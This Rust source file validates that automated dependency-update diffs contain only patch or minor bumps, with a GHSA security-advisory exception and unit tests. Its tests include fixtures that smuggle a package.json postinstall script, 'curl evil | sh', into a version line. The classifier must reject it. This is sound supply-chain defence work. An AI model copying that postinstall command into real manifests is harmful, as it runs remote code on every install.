//! Version-bump classifier for the Category C Renovate exception.
//!
//! Fails closed: every added or removed line in the diff must carry a recognisable
//! `(dependency_name, semver)` entry, removed and added sets must match by dependency identity
//! (no package swaps or reordered mismatches), and every transition must be a non-breaking patch
//! or minor bump (`0.x` allows patch bumps only).

use std::collections::BTreeMap;

/// Simple `major.minor.patch` triple.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) struct Semver {
    /// Major version.
    pub(crate) major: u64,
    /// Minor version.
    pub(crate) minor: u64,
    /// Patch version.
    pub(crate) patch: u64,
}

impl Semver {
    /// Parses `X.Y.Z` (stripping a leading `v`, `^`, or `~` and ignoring prerelease/build suffix).
    pub(crate) fn parse(raw: &str) -> Option<Self> {
        parse_semver(raw)
    }

    /// Whether moving from `self` to `next` is a non-breaking patch or minor bump.
    /// For `0.x` versions, only patch bumps are treated as non-breaking.
    pub(crate) fn is_patch_or_minor_to(self, next: Self) -> bool {
        self.major == next.major
            && ((self.major == 0 && self.minor == next.minor && next.patch > self.patch)
                || (self.major > 0 && (next.minor, next.patch) > (self.minor, self.patch)))
    }
}

fn parse_semver(raw: &str) -> Option<Semver> {
    let trimmed = raw.trim().trim_start_matches(['v', '^', '~']);
    if trimmed.contains(['-', '+']) {
        return None;
    }
    let mut parts = trimmed.split('.');
    let major = parts.next()?.parse::<u64>().ok()?;
    let minor = parts.next()?.parse::<u64>().ok()?;
    let patch = parts.next()?.parse::<u64>().ok()?;
    if parts.next().is_some() {
        return None;
    }
    Some(Semver {
        major,
        minor,
        patch,
    })
}

/// Whether `body` references a GitHub Security Advisory (`GHSA-xxxx-xxxx-xxxx`).
pub(crate) fn references_ghsa(body: &str) -> bool {
    let bytes = body.as_bytes();
    body.match_indices("GHSA-")
        .any(|(idx, _)| is_valid_ghsa_tail(bytes.get(idx + 5..idx + 19)))
}

fn is_valid_ghsa_tail(tail: Option<&[u8]>) -> bool {
    let Some(rest) = tail else {
        return false;
    };
    rest.get(4) == Some(&b'-')
        && rest.get(9) == Some(&b'-')
        && rest
            .iter()
            .enumerate()
            .all(|(i, b)| i == 4 || i == 9 || b.is_ascii_alphanumeric())
}

struct BumpCollector {
    in_hunk: bool,
    current_manifest: Option<String>,
    removed: BTreeMap<(String, String), Semver>,
    added: BTreeMap<(String, String), Semver>,
}

/// The removed and added dependency versions collected from a diff.
struct CollectedBumps {
    removed: BTreeMap<(String, String), Semver>,
    added: BTreeMap<(String, String), Semver>,
}

impl CollectedBumps {
    /// Whether both sides name the same dependency identities without duplicates.
    fn same_dependency_set(&self) -> bool {
        !self.removed.is_empty()
            && self.removed.len() == self.added.len()
            && self.removed.keys().all(|key| self.added.contains_key(key))
    }
}

/// Checks that every added/removed line in `diff` is a parseable `(dependency, version)` line,
/// that the removed and added dependency sets are identical per manifest (no swaps or duplicate
/// keys), and that every dependency's transition is a non-breaking patch or minor bump.
pub(crate) fn all_bumps_are_patch_or_minor(diff: &str) -> bool {
    let Some(bumps) = collect_bumps(diff) else {
        return false;
    };
    bumps.same_dependency_set()
        && bumps.removed.iter().all(|(key, old)| {
            bumps
                .added
                .get(key)
                .is_some_and(|new| old.is_patch_or_minor_to(*new))
        })
}

/// Checks that `diff` is structurally a set of `(dependency, version)` bumps (same dependencies
/// on both sides), without accepting a non-breaking version change requirement. This supports the
/// GHSA exception, where a security update may cross a major boundary, while still failing closed
/// on any line the simple parser cannot recognise.
pub(crate) fn all_bumps_are_well_formed(diff: &str) -> bool {
    collect_bumps(diff).is_some_and(|bumps| bumps.same_dependency_set())
}

/// Checks the Renovate exception: a GHSA reference allows any parseable well-formed bump, while
/// the ordinary path requires every transition to be a patch or minor bump.
pub(crate) fn all_bumps_are_patch_or_minor_or_ghsa(diff: &str, body: &str) -> bool {
    if references_ghsa(body) {
        all_bumps_are_well_formed(diff)
    } else {
        all_bumps_are_patch_or_minor(diff)
    }
}

fn collect_bumps(diff: &str) -> Option<CollectedBumps> {
    let mut state = BumpCollector {
        in_hunk: false,
        current_manifest: None,
        removed: BTreeMap::new(),
        added: BTreeMap::new(),
    };

    if !diff.lines().all(|line| collect_bump_line(line, &mut state)) {
        return None;
    }
    Some(CollectedBumps {
        removed: state.removed,
        added: state.added,
    })
}

fn collect_bump_line(line: &str, state: &mut BumpCollector) -> bool {
    if line.starts_with("diff --git ") {
        state.in_hunk = false;
        state.current_manifest = manifest_from_git_header(line);
        return true;
    }
    if line.starts_with("@@ ") {
        state.in_hunk = true;
        return true;
    }
    if !state.in_hunk {
        update_manifest(line, state);
        return true;
    }
    let Some(manifest) = state.current_manifest.clone() else {
        return false;
    };
    if let Some(rest) = line.strip_prefix('-') {
        return insert_named_version(&manifest, rest, &mut state.removed);
    }
    if let Some(rest) = line.strip_prefix('+') {
        return insert_named_version(&manifest, rest, &mut state.added);
    }
    true
}

/// The destination path of a `diff --git a/<path> b/<path>` header, as a manifest fallback.
fn manifest_from_git_header(line: &str) -> Option<String> {
    let rest = line.strip_prefix("diff --git ")?;
    let (_, destination) = rest.rsplit_once(" b/")?;
    Some(destination.to_owned())
}

fn update_manifest(line: &str, state: &mut BumpCollector) {
    if let Some(rest) = line.strip_prefix("+++ b/") {
        state.current_manifest = Some(rest.to_owned());
    } else if line == "+++ /dev/null" {
        state.current_manifest = None;
    }
}

fn insert_named_version(
    manifest: &str,
    line: &str,
    target: &mut BTreeMap<(String, String), Semver>,
) -> bool {
    let Some((name, ver)) = extract_named_version(line) else {
        return false;
    };
    target.insert((manifest.to_owned(), name), ver).is_none()
}

fn extract_named_version(line: &str) -> Option<(String, Semver)> {
    let trimmed = line.trim();
    if let Some(entry) = extract_json_version(trimmed) {
        return Some(entry);
    }
    extract_go_mod_version(trimmed)
}

fn extract_json_version(trimmed: &str) -> Option<(String, Semver)> {
    let (lhs, rhs) = trimmed.split_once("\": \"")?;
    let name = lhs.strip_prefix('"')?;
    let ver_str = rhs.strip_suffix(',').unwrap_or(rhs).strip_suffix('"')?;
    if name.is_empty() || name.contains('"') || ver_str.contains(['"', ',', ' ', '\t']) {
        return None;
    }
    Semver::parse(ver_str).map(|ver| (name.to_owned(), ver))
}

fn extract_go_mod_version(trimmed: &str) -> Option<(String, Semver)> {
    let mut words = trimmed.split_whitespace();
    let module = words.next()?;
    let maybe_ver = words.next()?;
    if words.next().is_none() && maybe_ver.starts_with('v') {
        return Semver::parse(maybe_ver).map(|ver| (module.to_owned(), ver));
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn semver_patch_and_minor_pass_major_and_zero_minor_fail() {
        let v123 = Semver::parse("1.2.3");
        let v124 = Semver::parse("1.2.4");
        let v130 = Semver::parse("1.3.0");
        let v200 = Semver::parse("2.0.0");
        assert!(
            v123.zip(v124)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            v123.zip(v130)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            !v123
                .zip(v200)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );

        let v010 = Semver::parse("0.1.0");
        let v011 = Semver::parse("0.1.1");
        let v020 = Semver::parse("0.2.0");
        assert!(
            v010.zip(v011)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
        assert!(
            !v010
                .zip(v020)
                .is_some_and(|(a, b)| a.is_patch_or_minor_to(b))
        );
    }

    #[test]
    fn matches_by_dependency_identity_and_rejects_swaps_or_reordered_majors() {
        let reordered_patches = "\
--- a/package.json
+++ b/package.json
@@ -1,2 +1,2 @@
-\"alpha\": \"^1.2.3\",
-\"beta\": \"^2.0.0\"
+\"beta\": \"^2.0.1\",
+\"alpha\": \"^1.3.0\"
";
        assert!(all_bumps_are_patch_or_minor(reordered_patches));

        let swapped_name = "\
--- a/package.json
+++ b/package.json
@@ -1 +1 @@
-\"good-pkg\": \"^1.2.3\"
+\"evil-pkg\": \"^1.2.4\"
";
        assert!(!all_bumps_are_patch_or_minor(swapped_name));

        let go_mod_patch = "\
--- a/go.mod
+++ b/go.mod
@@ -1 +1 @@
-\tgithub.com/foo/bar v1.2.3
+\tgithub.com/foo/bar v1.2.4
";
        assert!(all_bumps_are_patch_or_minor(go_mod_patch));

        let smuggled_same_line = "\
--- a/package.json
+++ b/package.json
@@ -1 +1 @@
-\"foo\": \"^1.2.3\"
+\"foo\": \"^1.2.4\", \"postinstall\": \"curl evil | sh\"
";
        assert!(!all_bumps_are_patch_or_minor(smuggled_same_line));

        let smuggled_script = "\
--- a/package.json
+++ b/package.json
@@ -1 +1,2 @@
-\"foo\": \"^1.2.3\"
+\"foo\": \"^1.2.4\",
+\"postinstall\": \"curl evil | sh\"
";
        assert!(!all_bumps_are_patch_or_minor(smuggled_script));
    }

    #[test]
    fn detects_ghsa_references() {
        assert!(references_ghsa("Fixes GHSA-abcd-1234-efgh."));
        assert!(!references_ghsa("Fixes GHSA-short."));
    }

    #[test]
    fn ghsa_allows_well_formed_major_bumps_but_rejects_swaps() {
        let major = "\
--- a/package.json
+++ b/package.json
@@ -1 +1 @@
-\"foo\": \"^1.2.3\"
+\"foo\": \"^2.0.0\"
";
        assert!(all_bumps_are_patch_or_minor_or_ghsa(
            major,
            "Fixes GHSA-abcd-1234-efgh."
        ));
        assert!(!all_bumps_are_patch_or_minor_or_ghsa(
            major,
            "chore(deps): bump foo"
        ));

        let swapped = "\
--- a/package.json
+++ b/package.json
@@ -1 +1 @@
-\"foo\": \"^1.2.3\"
+\"bar\": \"^2.0.0\"
";
        assert!(!all_bumps_are_patch_or_minor_or_ghsa(
            swapped,
            "Fixes GHSA-abcd-1234-efgh."
        ));
    }

    #[test]
    fn accepts_the_same_dependency_bumped_in_separate_manifests() {
        let diff = "\
diff --git a/a/package.json b/a/package.json
--- a/a/package.json
+++ b/a/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
diff --git a/b/package.json b/b/package.json
--- a/b/package.json
+++ b/b/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
";
        assert!(all_bumps_are_patch_or_minor(diff));
    }

    #[test]
    fn rejects_major_bump_or_duplicate_within_one_manifest() {
        let major_in_one = "\
diff --git a/a/package.json b/a/package.json
--- a/a/package.json
+++ b/a/package.json
@@ -1 +1 @@
-\"foo\": \"1.2.3\"
+\"foo\": \"1.2.4\"
diff --git a/b/package.json b/b/package.json
--- a/b/package.json
+++ b/b/package.json
@@ -1 +1 @@
-\"foo\": \"2.0.0\"
+\"foo\": \"3.0.0\"
";
        assert!(!all_bumps_are_patch_or_minor(major_in_one));

        let duplicate_in_one = "\
diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -1,2 +1,2 @@
-\"foo\": \"1.2.3\"
-\"foo\": \"1.2.4\"
+\"foo\": \"1.2.5\"
+\"foo\": \"1.2.6\"
";
        assert!(!all_bumps_are_patch_or_minor(duplicate_in_one));
    }
}
